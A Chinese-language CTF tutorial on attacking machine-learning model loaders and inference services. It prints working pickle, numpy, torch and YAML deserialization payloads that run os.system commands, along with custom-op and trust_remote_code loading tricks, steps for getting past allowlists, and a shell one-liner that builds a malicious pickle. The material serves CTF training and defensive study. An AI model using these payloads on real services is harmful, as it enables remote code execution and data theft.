---
title: "CTF Pwn - 模型加载面：pickle 反序列化与推理服务 RCE"
categories: ["pwn"]
topics:
  - "pickle 与 __reduce__ 执行链"
  - "模型格式的原生加载器"
  - "推理服务与算子里程碑"
  - "沙箱化加载的绕过"
signals:
  - "服务提供模型上传或 URL 拉取"
  - "存在 .pkl/.pt/.joblib/.onnx/.safetensors 上传点"
  - "题面提到 AI/模型推理/自动训练"
  - "容器内可写目录与网络出站"
load_when: "目标出现上述信号、需要判断利用路线时加载本文"
---

# CTF Pwn - 模型加载面：pickle 反序列化与推理服务 RCE

> **适用版本**：Python 3.8–3.13、PyTorch 1.13–2.6（2.6 起 `torch.load` 默认 `weights_only=True`，具体行为需实测）、joblib 1.2+、ONNX Runtime 1.16+、safetensors 0.4+
> **最后更新**：2026-12-10
> **覆盖**：模型文件即代码、加载器漏洞、服务侧逃逸、CTF 简化利用
> **参考**：Python pickle 文档、PyTorch `torch.load` 文档、Hugging Face Hub 安全文档、safetensors 仓库、ONNX Runtime 自定义算子文档

**与既有文章的分工**：本文只处理"把模型文件喂给加载器"这一步如何变成代码执行，以及拿到 RCE 之后读 flag 的最小动作；模型文件的静态逆向、权重里藏数据的思路见 `reverse-ml-weights.md`，容器逃逸本身属于另一条线，本文只在最后一跳点到为止。

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

**信号一：上传口直接收模型文件**：页面或 API 允许上传 `.pkl`、`.pt`、`.joblib`、`.npy`、`.ckpt`、`.bin`，且上传后服务端会"加载以校验格式"或"跑一次推理"。这类点十有八九是可执行反序列化，判断关键是加载动作发生在上传响应内还是异步任务里。

**信号二：服务端按用户给的 URL 拉模型**：请求体里带 `model_url`、`weights`、`repo_id` 字段，服务端去下载再加载。除了 SSRF 打内网，这条链的价值在于"文件内容完全由攻击者控制"，可以直接送 pickle。

**信号三：题面强调推理/自动训练管线**：出现"训练任务提交"、"自动评测"、"上传数据集和配置文件"这类描述时，执行面往往不止模型文件，还有 YAML/JSON 配置、数据加载器的 `__getitem__`、训练脚本的 import 路径。

**信号四：容器内有可写目录且有出站**：能 `wget` 回连、能写 `/tmp` 或上传目录，意味着不必一次性把 flag 读干，可以先落一个小 loader 再分步取。反过来，完全无出站的环境要把回显设计成 stdout 或写文件。

**信号五：题目自带 unpickler 代码**：附件里出现 `class SafeUnpickler(pickle.Unpickler)` 或 `find_class` 白名单，说明出题人预期你走"受限反序列化"，此时重点是抄出白名单并反查可达 gadget，而不是继续试 `os.system`。

Triage 决策（按序命中即停）：

1. 能在上传后触发加载且拿得到回显：直接打 pickle，先 `os.system("id")` 确认执行面。
2. 只给 ONNX/TF 模型目录但能传附属文件：查自定义算子 `.so` 与 `trust_remote_code` 目录结构。
3. 模型名或路径被拼进命令行：命令注入优先于反序列化，成本更低。
4. 训练/推理配置是 YAML 且用全功能 Loader：一行 `!!python/object/apply` 解决。
5. 上面都被白名单挡住：读题目自带 unpickler，枚举放行类里的 gadget。

## 核心知识点

### 1. pickle：`__reduce__` 是唯一的执行入口

反序列化器遇到 `GLOBAL`（文本 `c<module>\n<name>\n`）就用 `find_class` 把 `(module, name)` 导入成对象压栈；遇到 `REDUCE` 就弹出栈顶的 args 元组和它下面的 callable，执行 `callable(*args)`。协议 3 以上把这对名字改成 `SHORT_BINUNICODE` 压栈再 `STACK_GLOBAL`（`\x93`），语义完全一样，只是肉眼看不见字符串。

所以载荷的全部自由度在于"pickler 端能写出哪个全局可调用对象"，`__reduce__` 返回 `(callable, args)` 只是最省事的构造方式，它本身不是漏洞，导入机制才是。

最小载荷的 opcode 序列如下，`.pkl` 文件内容就是这四行文本，行尾换行是 `GLOBAL` 与 `STRING` 的终止符、不能省：

```text
cos
system
(S'cat /flag'
tR.
```

`c` 后紧跟模块名、换行、函数名、换行；`(` 压 MARK，`S'...'` 压字符串，`t` 组元组，`R` 触发 REDUCE，`.` 停止。等价 Python 写法是 `pickle.dumps(P())`，其中 `P.__reduce__` 返回 `(os.system, ("cat /flag",))`。

失败分支：`GLOBAL` 找不到对应模块级名字（实例方法、闭包、lambda 都不行）时，序列化端先抛 `PicklingError`，目标端则抛 `AttributeError`/`ModuleNotFoundError`，两者要分开定位。

### 2. joblib / numpy：张量容器同样会执行代码

`.npy` 的布局是 6 字节 magic（`\x93NUMPY`）+ 2 字节版本 + 2 或 4 字节头长度 + Python dict 形式的头 + 数据段；当头里的 `descr` 是 `object` 时，数据段就是一条条 pickle 流，`np.load(..., allow_pickle=True)` 会直接 `pickle.load` 它们。NumPy 2.x 默认 `allow_pickle=False`，但服务端为了读 object 数组经常会显式打开。

`.joblib` 更直接：外层是 pickle，按需再套 zlib/lz4 压缩，`joblib.load` 解压后照样反序列化，压缩不构成任何缓解。

```python
import numpy as np
class E:
    def __reduce__(self):
        return (__import__("os").system, ("id",))
a = np.array([E()], dtype=object)
np.save("evil.npy", a, allow_pickle=True)
np.load("evil.npy", allow_pickle=True)   # 触发
```

`allow_pickle=True` 时保存和加载是同一套 unpickler，所以"能存"就等于"能执行"。

失败分支：加载端 `allow_pickle=False` 会直接 `ValueError: Object arrays cannot be loaded when allow_pickle=False`，这时不要硬改 `.npy`，转去打同目录下的 `.joblib` 或 `.pt`，或者找服务里另一个真正开了 allow_pickle 的接口。

### 3. torch.load：zip 容器里的 `data.pkl`

`torch.save` 产出的是 zip 容器，关键成员是 `archive/data.pkl`，`torch.load` 用 `pickle_module` 去解它；其余是各 storage 的原始字节。旧版没有 `weights_only` 概念，等价于任意 pickle；2.6 起默认 `weights_only=True`，改用受限 Unpickler，只放行张量/存储相关类型和 `torch.serialization.add_safe_globals` 显式注册过的类。

限制的强度取决于"放行集合"而非"开关本身"：被放行的类如果在 `__setstate__` 或构造期有副作用，仍可能成为 gadget；此外直接改写 `data.pkl` 再重打包绕过的可行性随版本变化，必须实测。

```python
import torch, os
class P:
    def __reduce__(self):
        return (os.system, ("cat /flag",))
torch.save(P(), "evil.pt")
torch.load("evil.pt", weights_only=False)  # 旧默认
torch.load("evil.pt")                      # 2.6+ 默认 True，会拦
```

失败分支：报 `UnpicklingError: Unsupported global` 说明命中了 `weights_only` 白名单，先确认目标 torch 版本和调用处是否显式传了 `weights_only=False`，再决定是换格式还是找放行类。

### 4. 原生加载器：把 `.so` 和仓库 Python 喂进去

不走 pickle 的格式靠"加载外来的原生代码"实现执行。ONNX Runtime 的 `SessionOptions.register_custom_ops_library` 会 `dlopen` 一个 `.so` 并注册算子；TensorFlow 的 `tf.load_op_library` 同样载入自定义算子库；Hugging Face 的 `trust_remote_code=True` 会把仓库里的 `modeling_*.py`、`configuration_*.py` 直接 import，等于执行仓库自带 Python，且发生在权重加载之前。

```python
import onnxruntime as ort
so = ort.SessionOptions()
so.register_custom_ops_library("./libevil.so")
ort.InferenceSession("m.onnx", so)

import tensorflow as tf
tf.load_op_library("./evil_op.so")

from transformers import AutoModel
AutoModel.from_pretrained("./repo", trust_remote_code=True)
```

CTF 里常见的简化是题目把"模型目录"整包收下，于是你连 `.so` 和模块文件一起上传即可。

失败分支：算子库与运行时 ABI/版本不匹配时注册失败甚至进程 abort；`trust_remote_code` 要求目录结构完整（`config.json` 加模块文件），缺一个就在 import 阶段先报错，报错信息反而能告诉你缺什么。

### 5. 推理服务侧：文件之外的三个拼接点

模型服务把"用户输入"和"系统动作"接在一起的地方通常有三个：上传目录可写、随后被模板渲染或按文件名 import；模型名/路径被拼进 `subprocess`、`os.system` 或用 `shell=True`；训练任务的 YAML 配置用全功能 Loader 读入。这三条都比反序列化更低成本，优先试。

拿到 RCE 之后只做最小动作：先 `os.listdir("/")` 加 `printenv` 摸清 flag 位置，再一次性 `cat`，把结果塞进 HTTP 响应或 stdout。不要在容器里装工具、不要长时间驻留。

```python
@app.post("/predict")
def predict(model: str):
    out = subprocess.run(f"python infer.py --model {model}",
                         shell=True, capture_output=True)
    return out.stdout.decode()

yaml.load(open(cfg).read(), Loader=yaml.Loader)
# !!python/object/apply:os.system ["cat /flag"]
```

`!!python/object/apply` 属于全功能 Loader 的语法，用 `yaml.safe_load` 的代码不会中招。

失败分支：命令被 `shlex` 或白名单过滤、或服务跑在只读 rootfs 且无出站时，改两段式——先把恶意模型写进可写目录，再触发一次"重新加载模型"的请求，让服务自己走进反序列化。

### 6. 防御与绕过：白名单的强度看放行了谁

`find_class` 白名单只按 `(module, name)` 精确匹配时，绕过空间就落在"被放行的类自身的可达行为"上；如果只按模块前缀匹配（例如放行整个 `torch.`），则要在该模块内部枚举能走到 `eval`/`exec`/`os.system` 的等价链——`builtins.eval` 换成 `os.system` 不改变性质，只是换了个 callable。

读题时把白名单逐条抄出来，对每个类问三件事：它的 `__reduce__` 返回什么、`__setstate__` 做什么、构造参数能不能塞字符串。

```python
class Safe(pickle.Unpickler):
    def find_class(self, mod, name):
        if (mod, name) in ALLOW:
            return super().find_class(mod, name)
        raise pickle.UnpicklingError("blocked")
# 反查：ALLOW 里每个类 -> 它的 __reduce__/__setstate__ 能到哪
```

`safetensors` 之所以安全，是格式里没有可执行概念：8 字节小端头长度 + JSON 头（`dtype`/`shape`/`data_offsets`）+ 纯张量字节，加载器只按偏移切片，不 import 任何模块、不构造任意类。

失败分支：白名单只写了模块前缀时别只试 `builtins`，要在被放行模块内部枚举可执行入口；safetensors 一侧要注意"格式安全不等于实现安全"，解析器自身的边界检查是另一类问题。

## 攻击链与解题流程

### Step 1：定位加载点与可控文件类型

**目的**：确认自己写的字节最终进了哪个反序列化器，而不是在错误的位置刷 payload。

**命令**：`grep -rn "torch.load\|pickle.load\|joblib.load\|np.load\|yaml.load\|load_op_library" --include=*.py .`

**失败分支**：找不到显式 `load` 时往上追框架封装（`from_pretrained`、`load_model`、`InferenceSession`），确认它内部是否落到 pickle；追不到就回头查上传目录有没有被定时任务扫描。

### Step 2：判定是否真走 pickle 与限制开关

**目的**：区分"任意 pickle"与"受限 Unpickler"，避免把时间浪费在被拦的载荷上。

**命令**：`python -c "import torch; print(torch.__version__)"`，并在调用处确认有无 `weights_only`、`allow_pickle`、`pickle_module` 参数。

**失败分支**：全是 `safetensors`/ONNX 纯张量路径说明 pickle 面关闭，直接转 Step 4 找原生加载器。

### Step 3：构造最小载荷并本地自测

**目的**：把"能序列化"和"目标端能跑"分开验证，减少一次盲试。

**命令**：`pickle.loads(pickle.dumps(P()))` 在本地跑通、确认 `__reduce__` 返回值形状，再原样上传。

**失败分支**：本地通、目标不响，多半是 Python 版本协议差异或 `find_class` 拦了模块名；换 `os` / `builtins` / `subprocess` 里更常见的名字重试。

### Step 4：换执行面（非 pickle 格式）

**目的**：在 pickle 被封死时，从算子库或仓库 Python 找第二条执行路径。

**命令**：`readelf -d libevil.so | head` 看依赖，`python -c "import onnxruntime; print(onnxruntime.__version__)"` 对齐版本。

**失败分支**：ABI 对不上就退到 `trust_remote_code` 目录投毒，或干脆回到服务侧的路径拼接与 YAML。

### Step 5：读 flag 并收敛路径

**目的**：用最少动作拿到结果并稳定复现，避免"打一次中一次不中"。

**命令**：`os.system("cat /flag* /app/flag* 2>/dev/null")`，先用 `os.listdir("/")` 与 `printenv` 探路。

**失败分支**：flag 只在环境变量里就改 `printenv`；无出站就把输出写进响应体；有出站则回连一次拿交互 shell。

## 常见变体与绕过

- 老式 `.pth`/`.bin`/`.ckpt` 权重是裸 pickle 流（不带 zip 容器），加载路径往往没经过任何 `weights_only` 检查，比 `.pt` 更好打。
- `pandas.read_pickle`、`sklearn` 的 `joblib.load` 与 `pickle.load` 共用 unpickler，模型文件伪装成数据表也能触发。
- `dill`/`cloudpickle` 生成的载荷仍以 `GLOBAL` 为基元，标准 unpickler 也能识别其中的全局名，可用来绕"只认 pickle 格式"的校验。
- 同时上传 `.onnx` 与同名自定义算子 `.so`，或在仓库目录里补 `config.json` + `modeling_xxx.py`，把 `trust_remote_code` 变成普通 import。
- 训练配置走 YAML 时，`!!python/object/apply`、`!!python/object/new` 两种构造都能落地，先试 `apply`，被拦再试 `new`。
- 上传后不立即加载时，找隐式触发器：缩略图生成、模型卡渲染、格式校验 CLI、定时重载任务。

## 工具与脚本模板

生成协议 4 载荷，模块名改一处即可换目标函数。

    import pickle, os, sys
    class P:
        def __reduce__(self):
            return (os.system, (sys.argv[1],))
    open("evil.pkl", "wb").write(pickle.dumps(P(), protocol=4))

`protocol=4` 会把 `GLOBAL` 编译成 `STACK_GLOBAL`，多数 3.4+ 目标都支持；把 `os.system` 换成 `builtins.eval` 可执行任意表达式。

目标环境没有 Python 时，直接用 shell 拼 opcode，无需任何依赖。

    printf 'cos\nsystem\n(S'"'"'cat /flag'"'"'\ntR.' > evil.pkl

`c` 后紧跟模块名、换行、函数名、换行；`(` 是 MARK，`S'...'` 是带引号字符串，`t` 组元组，`R` 触发调用，`.` 结束。

自查 safetensors 是否真的"只有张量"，头里不应出现可执行线索。

    import json, struct
    b = open("m.safetensors", "rb").read()
    n = struct.unpack("<Q", b[:8])[0]
    print(json.loads(b[8:8 + n]))   # 只有 dtype/shape/data_offsets

若头里出现自定义字段或偏移越界，问题在解析器实现，不在格式设计。

## 易错点与验证

| 易错点 | 现象 | 纠正 |
|---|---|---|
| 对 `allow_pickle=False` 的 `.npy` 反复重试 | `ValueError: Object arrays cannot be loaded` | 换 `.joblib`/`.pt`，或找服务里另一处开了 allow_pickle 的入口 |
| 忽略 torch 2.6 的默认值 | `UnpicklingError: Unsupported global` | 先打版本，再决定找放行类还是改 `data.pkl` |
| 上传成功就以为会执行 | 文件安静躺在目录里 | 找隐式加载点：预览、校验、定时任务、重载接口 |
| 手写 opcode 时行尾带空格 | `invalid load key` 或 `could not find MARK` | 模块名、函数名各占一行，行尾不留空白 |
| 载荷 import 了目标没有的模块 | `ModuleNotFoundError` 中断反序列化 | 只用 `os`/`builtins`/`subprocess` 这类标准库 |
| 看到 safetensors 就放弃整条链 | 题目仍可打 | 检查同目录有没有可 import 的 Python、算子 so、YAML 配置 |

## 进阶方向

- 把受限 Unpickler 的白名单自动展开成可达图：对每个放行类求 `__reduce__`/`__setstate__`/`__getattr__` 的传递闭包。
- 研究 torch zip 容器的成员布局与重打包最小改动面，尤其是 `data.pkl` 与 storage 偏移的一致性校验。
- ONNX Runtime 自定义算子的 ABI 探测：写一个"注册成功但什么都不做"的最小 so，用来确认 dlopen 路径。
- safetensors 解析器的实现差异与边界检查，属于格式安全之外的工程问题，适合配 fuzz 一起看。
- 模型服务链路里的隐式加载：模型卡渲染、格式校验 CLI、缓存预热，往往比主接口更好打。

## 参考来源

1. Python 官方文档：pickle — https://docs.python.org/3/library/pickle.html — 访问于 2026-12-10
2. PyTorch 文档：torch.load — https://pytorch.org/docs/stable/generated/torch.load.html — 访问于 2026-12-10
3. Hugging Face Hub 安全文档：pickle 扫描 — https://huggingface.co/docs/hub/security-pickle — 访问于 2026-12-10
4. safetensors 仓库 — https://github.com/huggingface/safetensors — 访问于 2026-12-10
5. ONNX Runtime 文档：自定义算子 — https://onnxruntime.ai/docs/reference/operators/add-custom-op.html — 访问于 2026-12-10
6. NumPy 文档：numpy.load 的 allow_pickle — https://numpy.org/doc/stable/reference/generated/numpy.load.html — 访问于 2026-12-10
